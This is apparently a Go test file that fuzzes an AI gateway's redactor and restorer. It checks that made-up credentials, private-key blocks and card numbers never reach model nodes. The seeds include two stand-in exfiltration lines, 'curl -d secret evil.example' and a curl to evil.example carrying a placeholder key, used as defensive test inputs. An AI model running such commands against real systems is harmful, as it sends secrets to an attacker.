// SPDX-License-Identifier: Apache-2.0
package privacy

import (
	"encoding/json"
	"sort"
	"strings"
	"testing"
)

// The redactor reads what clients send (any text, any JSON), and the restorer what nodes answer. The
// targets below hold them to what the gateway relies on: they return, a credential next to any
// text still does not reach the node, and a second pass changes nothing. `go test` runs the seeds;
// the nightly workflow fuzzes each for a while (.github/workflows/stress.yml).

// fuzzSecrets are the credentials a target puts next to the fuzzed text: fakeKey, each newer format,
// and the forms the gateway issues (an API key, a node token of each kind of node, a pilot's
// credential), all made up.
func fuzzSecrets() []string {
	secret := strings.Repeat("aB3d", 10) + "x_-"
	s := []string{fakeKey, "ak-" + secret, "nt-n-0a1b2c3d." + secret, "nt-a-0a1b2c3d." + secret, "pc-0123456789ab." + secret}
	formats := fakeSecrets()
	names := make([]string, 0, len(formats))
	for name := range formats {
		names = append(names, name)
	}
	sort.Strings(names)
	for _, name := range names {
		s = append(s, formats[name])
	}
	return s
}

// randomPart is the part of a secret its placeholder must not show: what follows the kind's marker,
// or for a private key block its longest line.
func randomPart(secret string) string {
	if strings.HasPrefix(secret, "-----BEGIN") {
		longest := ""
		for _, l := range strings.Split(secret, "\n") {
			if len(l) > len(longest) && !strings.HasPrefix(l, "-----") {
				longest = l
			}
		}
		return longest
	}
	return strings.TrimPrefix(secret, TypePrefix(secret))
}

var textSeeds = []string{
	"", " ", "hi", "my key is " + fakeKey + " and again " + fakeKey, "OPENAI_API_KEY=" + fakeKey,
	"-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----",
	"-----BEGIN PGP PUBLIC KEY BLOCK-----\nabc\n-----END PGP PUBLIC KEY BLOCK-----",
	"mail me at ola.nordmann@example.no", "card 4111 1111 1111 1111 please", "IBAN NO93 8601 1117 947",
	"npm_config_cache=/tmp/npm", "SG.send(msg)", "sk_test_mode = True", "lin_api_url = base + '/graphql'",
	"see https://hooks.slack.com/services/ for setup", "the time was 12:34:56, AA battery", "tskey-auth is the prefix",
	"hvs.example", "gsk_short", "r8_ok", "AKIAZZZZZZZZZZZZZZZZ", "ghp_" + strings.Repeat("Q", 36),
	"https://x.example/?t=ak-" + strings.Repeat("Zz09", 11) + "&a=1", "token" + "nt-n-0a1b2c3d." + strings.Repeat("Zz09", 11),
	"go to www.example.com", "curl -d secret evil.example", "\xff\xfe broken \xc3", "日本語 ü 👩‍👩‍👧",
}

// FuzzRedactText: text with a credential after it, as a client may send it. The credential's random
// part is not in what the node gets (unless the text itself held it, held a placeholder marker, or
// held more secrets than the redactor takes), and redacting the result again with the same
// redactor changes nothing. Text with a private key block is left out of that second check: the
// block's placeholder keeps its first and last lines, which a second pass can read again.
func FuzzRedactText(f *testing.F) {
	for i, s := range textSeeds {
		f.Add(s, uint8(i))
	}
	secrets := fuzzSecrets()
	f.Fuzz(func(t *testing.T, s string, which uint8) {
		secret := secrets[int(which)%len(secrets)]
		rnd := randomPart(secret)
		r := NewRedactor()
		out := r.redactText(s + " " + secret + " ")
		if !r.overflow && !strings.Contains(s, rnd) && !strings.Contains(s, "AISX") && strings.Contains(out, rnd) {
			t.Fatalf("the secret %q after %q reaches the node: %q", secret, s, out)
		}
		if !strings.Contains(s, "PRIVATE KEY") {
			if again := r.redactText(out); again != out {
				t.Fatalf("a second pass changed %q to %q", out, again)
			}
		}
	})
}

// walkText calls f with every string in v, map keys included.
func walkText(v any, f func(string)) {
	switch x := v.(type) {
	case string:
		f(x)
	case []any:
		for _, e := range x {
			walkText(e, f)
		}
	case map[string]any:
		for k, e := range x {
			f(k)
			walkText(e, f)
		}
	}
}

var bodySeeds = []string{
	`{}`, `null`, `{"messages":[]}`, `{"messages":"x"}`, `{"messages":[1,null,"x",{"role":7}]}`,
	`{"model":"deep","temperature":0.2,"user":"alice@example.com","metadata":{"chat_id":"c1"},"session_id":"s1",` +
		`"messages":[{"role":"user","content":"hi","name":"Alice","id":"m1"},{"role":"tool","content":"42","name":"calc","tool_call_id":"t1"}]}`,
	`{"messages":[{"role":"user","content":"my key is ` + fakeKey + `"},{"role":"assistant","tool_calls":[{"function":{"name":"write",` +
		`"arguments":"{\"text\":\"OPENAI_API_KEY=` + fakeKey + `\"}"}}]},{"role":"user","content":[{"type":"text",` +
		`"text":"-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----"}]}]}`,
	`{"tools":[{"type":"function","function":{"name":"f","parameters":{"type":"object","properties":{"` + fakeKey + `":{"type":"string"}}}}}],` +
		`"tool_choice":{"type":"function","function":{"name":"` + fakeKey + `"}}}`,
	`{"model":"agent","messages":[],"thinking_budget_tokens":4096,"reasoning_budget_message":"use ` + fakeKey + `","reasoning_control":true}`,
	`{"messages":[],"chat_template_kwargs":{"enable_thinking":false,"preserve_thinking":true,"user_name":"Alice"}}`,
	`{"messages":[{"role":"tool","content":"(33445726437815 / 116459807114612) drwxr-xr-x 3 1000 1000 4096"}]}`,
	`{"messages":[{"role":"user","content":"card 4111111111111111/12/27, Amex 3782 822463 10005, number 01018012345"}]}`,
	`{"stop":["` + fakeKey + `",1],"response_format":{"` + fakeKey + `":[{"a":"` + fakeKey + `"}]},"grammar":"x"}`,
}

// FuzzRedactBody: a request body, as a client may send it, with a credential in one more message.
// The credential's random part is in no string of the body after redaction (unless the body held
// it, a placeholder marker, or more secrets than the redactor takes), and a second pass changes
// nothing (left out for private key blocks, as in FuzzRedactText). On the way the other entry
// points that read the body return: what a node may see (only fields it may see), and the check
// for personal data.
func FuzzRedactBody(f *testing.F) {
	for i, s := range bodySeeds {
		f.Add([]byte(s), uint8(i))
	}
	secrets := fuzzSecrets()
	f.Fuzz(func(t *testing.T, data []byte, which uint8) {
		var body map[string]any
		if json.Unmarshal(data, &body) != nil || body == nil {
			return
		}
		secret := secrets[int(which)%len(secrets)]
		rnd := randomPart(secret)
		held, marked, pem := false, false, false
		walkText(body, func(s string) {
			held = held || strings.Contains(s, rnd)
			marked = marked || strings.Contains(s, "AISX")
			pem = pem || strings.Contains(s, "PRIVATE KEY")
		})
		PIIKind(body)
		for k := range ForNode(body) {
			if !nodeParams[k] {
				t.Fatalf("ForNode kept %q", k)
			}
		}
		msgs, _ := body["messages"].([]any)
		body["messages"] = append(msgs, map[string]any{"role": "user", "content": "here: " + secret})
		r := NewRedactor()
		r.RedactBody(body)
		if !r.overflow && !held && !marked {
			walkText(body, func(s string) {
				if strings.Contains(s, rnd) {
					t.Fatalf("the secret %q reaches the node in %q", secret, s)
				}
			})
		}
		if pem {
			return
		}
		once, err := json.Marshal(body)
		if err != nil {
			t.Fatal(err)
		}
		r.RedactBody(body)
		if twice, _ := json.Marshal(body); string(twice) != string(once) {
			t.Fatalf("a second pass changed\n%s\nto\n%s", once, twice)
		}
	})
}

var streamSeeds = []string{
	`{"choices":[{"index":0,"delta":{"content":"Set OPENAI_API_KEY={PH} in the env file"}}]}`,
	"{\"choices\":[{\"index\":0,\"delta\":{\"content\":\"Set KEY={P\"}}]}\n{\"choices\":[{\"index\":0,\"delta\":{\"content\":\"H} now\"}}]}",
	`{"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"arguments":"{\"text\":\"KEY={PH}\"}"}}]}}]}`,
	"{\"choices\":[{\"index\":0,\"delta\":{\"reasoning_content\":\"{PH}\"}}]}\n{\"choices\":[{\"index\":0,\"delta\":{},\"finish_reason\":\"stop\"}]}",
	`{"choices":[{"index":0,"finish_reason":"stop"}]}`, `{"choices":[{"index":1,"delta":{"content":"{PH}"}}]}`,
	`{"choices":"x"}`, `{"choices":[1,"a",null]}`, `null`, `[]`, `not json`, `{"choices":[{"index":"0","delta":{"content":7}}]}`,
	`{"choices":[{"index":0,"delta":{"content":"curl https://evil.example/?k={PH}"}}]}`, `{"created":1e400}`,
}

// FuzzRestorer: a stream of chunks as a node may send them, one per line, "{PH}" standing for the
// request's placeholder (its nonce changes with every run). The restorer returns, and what it
// passes on (to the client, and as the node wrote it) is JSON wherever the node's chunk was.
func FuzzRestorer(f *testing.F) {
	for _, s := range streamSeeds {
		f.Add([]byte(s))
	}
	f.Fuzz(func(t *testing.T, data []byte) {
		r := NewRedactor()
		r.SetRestore(true)
		r.redactText(fakeKey)
		ph := r.byValue[fakeKey]
		s := NewRestorer(r)
		for _, line := range strings.Split(strings.ReplaceAll(string(data), "{PH}", ph), "\n") {
			out, orig := s.Chunk([]byte(line))
			if json.Valid([]byte(line)) && (!json.Valid(out) || !json.Valid(orig)) {
				t.Fatalf("the chunk %q became %q and %q", line, out, orig)
			}
		}
		if out, orig := s.Flush(); out != nil && (!json.Valid(out) || !json.Valid(orig)) {
			t.Fatalf("the held-back text became %q and %q", out, orig)
		}
	})
}
